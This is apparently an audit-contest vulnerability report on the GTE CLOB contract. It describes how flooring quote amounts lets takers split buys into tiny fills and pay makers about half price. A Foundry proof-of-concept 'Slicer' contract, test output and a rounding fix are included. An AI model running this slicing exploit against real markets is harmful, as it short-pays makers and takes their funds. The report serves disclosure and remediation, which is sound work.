<!-- box: Title -->

# `_matchIncomingOrder` floors each buy's quote amount, so sliced fill orders pay makers half price

<!-- box: Asset / component -->
**Asset / component:** `CLOB` market contract (`contracts/clob/CLOB.sol:817-821`, `contracts/clob/CLOB.sol:836-837`) and `BookLib.getQuoteTokenAmount` (`contracts/clob/types/Book.sol:471-477`), code-423n4/2025-07-gte-clob at commit 92a8839.

<!-- box: Severity claimed -->
**Severity claimed:** Medium. Makers leak value through a repeatable rounding path under stated external requirements: a low-decimals quote token and gas per fill cheaper than the value saved.

<!-- box: Impact category -->
**Impact category:** Rounding / Overflows (README area of concern): the maker is short-paid.

<!-- box: Summary -->
## Summary
For a taker buy, every match charges the taker `floor(baseDelta * price / baseSize)` quote atoms and credits the maker the same floored amount, and fill orders have no minimum size. A taker who splits a purchase into fills worth just under 2 quote atoms pays 1 atom each; on a 2-decimals quote market the maker receives 500 atoms for base worth 995.

<!-- box: Vulnerability details -->
## Vulnerability details
Each match's quote amount is floored:

```solidity
// contracts/clob/types/Book.sol:471-477
function getQuoteTokenAmount(Book storage self, uint256 price, uint256 baseAmount)
    internal
    view
    returns (uint256 quoteAmount)
{
    return baseAmount * price / self.config().baseSize; // <- rounds down in the buyer's favour
}
```

`_matchIncomingOrder` uses that value both for the taker's debit and for the maker's credit:

```solidity
// contracts/clob/CLOB.sol:817-821
if (amountIsBase) {
    // denominated in base
    matchData.baseDelta = (matchedBase.min(takerOrder.amount) / lotSize) * lotSize;
    matchData.quoteDelta = ds.getQuoteTokenAmount(matchedPrice, matchData.baseDelta); // <- floored
    matchData.matchedAmount = matchData.baseDelta;

// contracts/clob/CLOB.sol:836-837
if (takerOrder.side == Side.BUY) {
    TransientMakerData.addQuoteToken(makerOrder.owner, matchData.quoteDelta); // <- maker paid the floored amount
```

The taker is then debited the same total at `contracts/account-manager/AccountManager.sol:242`. The only amount guard, `CLOB.sol:439`, reverts only when the quote amount is 0. `postFillOrder` (`CLOB.sol:338-352`) applies no minimum order size, so the taker chooses the size of every match.

With a 2-decimals quote token, `baseSize = 1e18` and a price of 100 atoms per token ($1.00), a slice of 0.0199 tokens costs `0.0199e18 * 100 / 1e18 = 1.99`, floored to 1 atom.

<!-- box: Impact -->
## Impact
The maker of a resting ask is paid about half its price for what a taker buys this way. In the test, an honest maker sells 10 tokens at $1.00. The taker sends 500 immediate-or-cancel buys of 0.0199 tokens in 5 transactions and receives 9.945025 tokens after the taker fee. The taker pays 500 atoms ($5.00) and the maker receives 500 atoms, while the same base at the maker's price is `500 * 0.0199 * 100 = 995` atoms ($9.95). The maker is short-paid 495 atoms, `495 / 995 = 49.75%` of the sale.

Preconditions:
- The market's quote token has few decimals, so one atom has real value. `CLOBManager.createMarket` (`CLOBManager.sol:166-184`) accepts a token of any decimals; the market creator acts normally and the taker is any account.
- The taker's gas per fill costs less than the value saved per fill. The 6-decimals companion test measures 4,550,359 gas for 100 slices. On a 6-decimals (USDC-like) quote market the discount is the same but saves only 99 atoms of 1e-6 dollars per 100 slices, which is dust.

This is not the README's "CLOB Fill Rounding" known issue, which rounds base amounts down to the lot: here `lotSizeInBase = 1` and the loss comes from the quote floor.

<!-- box: Proof of concept -->
## Proof of concept
The test uses the contest's `PoCTestBase`, so `AccountManager`, `CLOBManager` and the `CLOB` proxy are the real contracts. `DecimalsToken` stands in for a real low-decimals stablecoin: it is a plain OpenZeppelin ERC20 whose only change is `decimals()`, and the real behaviour it imitates is the token decimals that `CLOBManager.createMarket` reads at `contracts/clob/CLOBManager.sol:174` to set the market's `quoteSize`. `Slicer` is an ordinary taker contract that owns its own account.

Save as `test/c4-poc/SubAtomSlices.t.sol`:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {PoCTestBase} from "test/c4-poc/PoCTestBase.t.sol";
import {ICLOB} from "contracts/clob/ICLOB.sol";
import {CLOB} from "contracts/clob/CLOB.sol";
import {Side} from "contracts/clob/types/Order.sol";
import {SettingsParams} from "contracts/clob/ICLOBManager.sol";
import {AccountManager} from "contracts/account-manager/AccountManager.sol";
import {ERC20} from "@openzeppelin/token/ERC20/ERC20.sol";

contract DecimalsToken is ERC20 {
    uint8 internal immutable _d;

    constructor(string memory n, uint8 d) ERC20(n, n) {
        _d = d;
    }

    function decimals() public view override returns (uint8) {
        return _d;
    }

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

/// Ordinary taker contract: owns its own account and sends many small IOC buys in one transaction.
contract Slicer {
    function run(CLOB clob, uint256 slice, uint256 priceLimit, uint256 n) external {
        ICLOB.PostFillOrderArgs memory f = ICLOB.PostFillOrderArgs({
            amount: slice,
            priceLimit: priceLimit,
            side: Side.BUY,
            amountIsBase: true,
            fillOrderType: ICLOB.FillOrderType.IMMEDIATE_OR_CANCEL
        });
        for (uint256 i; i < n; i++) {
            clob.postFillOrder(address(this), f);
        }
    }

    function depositAll(AccountManager am, address token) external {
        uint256 bal = ERC20(token).balanceOf(address(this));
        ERC20(token).approve(address(am), bal);
        am.deposit(address(this), token, bal);
    }
}

contract SubAtomSlicesPoC is PoCTestBase {
    address maker = makeAddr("maker");

    function _fund(address user, address token, uint256 amount) internal {
        DecimalsToken(token).mint(user, amount);
        vm.startPrank(user);
        ERC20(token).approve(address(accountManager), amount);
        accountManager.deposit(user, token, amount);
        vm.stopPrank();
    }

    function _ask(CLOB c, address user, uint256 amount, uint256 price) internal {
        ICLOB.PostLimitOrderArgs memory args = ICLOB.PostLimitOrderArgs({
            amountInBase: amount,
            price: price,
            cancelTimestamp: 0,
            side: Side.SELL,
            clientOrderId: 0,
            limitOrderType: ICLOB.LimitOrderType.GOOD_TILL_CANCELLED
        });
        vm.prank(user);
        c.postLimitOrder(user, args);
    }

    function test_submissionValidity_subAtomSlicesBuyAtHalfPrice() public {
        DecimalsToken q2 = new DecimalsToken("GUSD2", 2); // 2-decimals dollar token: 1 atom = $0.01
        DecimalsToken b18 = new DecimalsToken("BASE18", 18);
        // price unit: quote atoms per 1e18 base. $1.00 = 100. tick = 1 atom, min order = 1 token.
        CLOB m = CLOB(
            clobManager.createMarket(
                address(b18),
                address(q2),
                SettingsParams({
                    owner: address(this),
                    maxLimitsPerTx: 20,
                    minLimitOrderAmountInBase: 1 ether,
                    tickSize: 1,
                    lotSizeInBase: 1
                })
            )
        );

        // Honest maker sells 10 tokens at $1.00 (expects $10.00 = 1000 atoms, less 3 bps maker fee).
        _fund(maker, address(b18), 10 ether);
        _ask(m, maker, 10 ether, 100);

        // Taker: a plain contract account with $10.
        Slicer s = new Slicer();
        q2.mint(address(s), 1000);
        s.depositAll(accountManager, address(q2));

        // each slice: 0.0199 token = 1.99 atoms of value, pays floor(1.99) = 1 atom
        uint256 slice = 0.0199 ether;
        assertEq(m.getQuoteTokenAmount(100, slice), 1);
        uint256 n = 500; // 500 fills, split over 5 transactions of 100 fills
        for (uint256 i; i < 5; i++) {
            s.run(m, slice, 100, n / 5);
        }

        uint256 baseBought = accountManager.getAccountBalance(address(s), address(b18));
        uint256 quotePaid = 1000 - accountManager.getAccountBalance(address(s), address(q2));
        uint256 makerGot = accountManager.getAccountBalance(maker, address(q2));
        uint256 fairAtoms = (n * slice * 100) / 1e18; // 995 atoms = $9.95

        assertEq(quotePaid, 500, "taker paid $5.00");
        assertEq(fairAtoms, 995, "for base worth $9.95 at the maker's price");
        assertGt(baseBought, 9.94 ether, "taker holds 9.95 tokens less 5 bps taker fee");
        assertEq(makerGot, 500, "maker received $5.00 for 9.95 tokens (maker fee floors to 0)");
        assertEq(fairAtoms - makerGot, 495, "maker short-paid by $4.95 = 49.7% of the sale");
        emit log_named_uint("base bought (wei)", baseBought);
        emit log_named_uint("quote paid (atoms, 2 decimals)", quotePaid);
        emit log_named_uint("fair cost at maker price (atoms)", fairAtoms);
    }

    // Same mechanics on an 18-decimals base / 6-decimals quote market (USDC-like): the discount is the same
    // ~50% but one atom is 1e-6 dollars, so this variant is dust.
    function test_submissionValidity_sixDecimalQuoteSlicesAreDust() public {
        DecimalsToken q6 = new DecimalsToken("USD6", 6);
        DecimalsToken b18 = new DecimalsToken("BASE18b", 18);
        CLOB m = CLOB(
            clobManager.createMarket(
                address(b18),
                address(q6),
                SettingsParams({
                    owner: address(this),
                    maxLimitsPerTx: 20,
                    minLimitOrderAmountInBase: 0.01 ether,
                    tickSize: 1e4,
                    lotSizeInBase: 1
                })
            )
        );
        _fund(maker, address(b18), 10 ether);
        _ask(m, maker, 10 ether, 1e6);
        Slicer s = new Slicer();
        q6.mint(address(s), 1e6);
        s.depositAll(accountManager, address(q6));
        uint256 slice = 1.999999e12; // 1.999999 atoms of value
        uint256 g = gasleft();
        s.run(m, slice, 1e6, 100);
        g -= gasleft();
        uint256 paid = 1e6 - accountManager.getAccountBalance(address(s), address(q6));
        assertEq(paid, 100, "100 atoms paid for 199.9999 atoms of value");
        emit log_named_uint("gas for 100 slices", g);
        emit log_named_uint("atoms gained (1e-6 USD each)", 99);
    }
}
```

Run from the repository root:

```bash
forge test --match-path test/c4-poc/SubAtomSlices.t.sol --match-test submissionValidity -vv
```

Output of the same file, run from a scratch folder (hence the path in the first line), compiler warnings removed:

```text
Ran 2 tests for test/review/W/SubAtomSlices.t.sol:SubAtomSlicesPoC
[PASS] test_submissionValidity_sixDecimalQuoteSlicesAreDust() (gas: 7277357)
Logs:
  gas for 100 slices: 4550359
  atoms gained (1e-6 USD each): 99

[PASS] test_submissionValidity_subAtomSlicesBuyAtHalfPrice() (gas: 25260342)
Logs:
  base bought (wei): 9945025000000000000
  quote paid (atoms, 2 decimals): 500
  fair cost at maker price (atoms): 995

Suite result: ok. 2 passed; 0 failed; 0 skipped; finished in 44.42ms (42.91ms CPU time)

Ran 1 test suite in 48.91ms (44.42ms CPU time): 2 tests passed, 0 failed, 0 skipped (2 total tests)
```

<!-- box: Recommended fix -->
## Recommended fix
Round the quote amount up when the taker is buying, so the taker, not the maker, carries the remainder of each match. Untested.

```diff
--- a/contracts/clob/CLOB.sol
+++ b/contracts/clob/CLOB.sol
@@ -817,7 +817,9 @@
         if (amountIsBase) {
             // denominated in base
             matchData.baseDelta = (matchedBase.min(takerOrder.amount) / lotSize) * lotSize;
-            matchData.quoteDelta = ds.getQuoteTokenAmount(matchedPrice, matchData.baseDelta);
+            matchData.quoteDelta = takerOrder.side == Side.BUY
+                ? matchData.baseDelta.fullMulDivUp(matchedPrice, ds.config().baseSize)
+                : ds.getQuoteTokenAmount(matchedPrice, matchData.baseDelta);
             matchData.matchedAmount = matchData.baseDelta;
```

The quote-denominated branch at `CLOB.sol:826` floors the same way and needs the same change, with a check that the rounded-up amount stays within the taker's quote budget.

<!-- box: References -->
## References
- https://github.com/code-423n4/2025-07-gte-clob/blob/main/contracts/clob/types/Book.sol#L471-L477
- https://github.com/code-423n4/2025-07-gte-clob/blob/main/contracts/clob/CLOB.sol#L817-L837
- https://github.com/code-423n4/2025-07-gte-clob/blob/main/contracts/clob/CLOB.sol#L338-L352
- https://github.com/code-423n4/2025-07-gte-clob/blob/main/contracts/account-manager/AccountManager.sol#L242
- https://github.com/code-423n4/2025-07-gte-clob/blob/main/contracts/clob/CLOBManager.sol#L166-L184
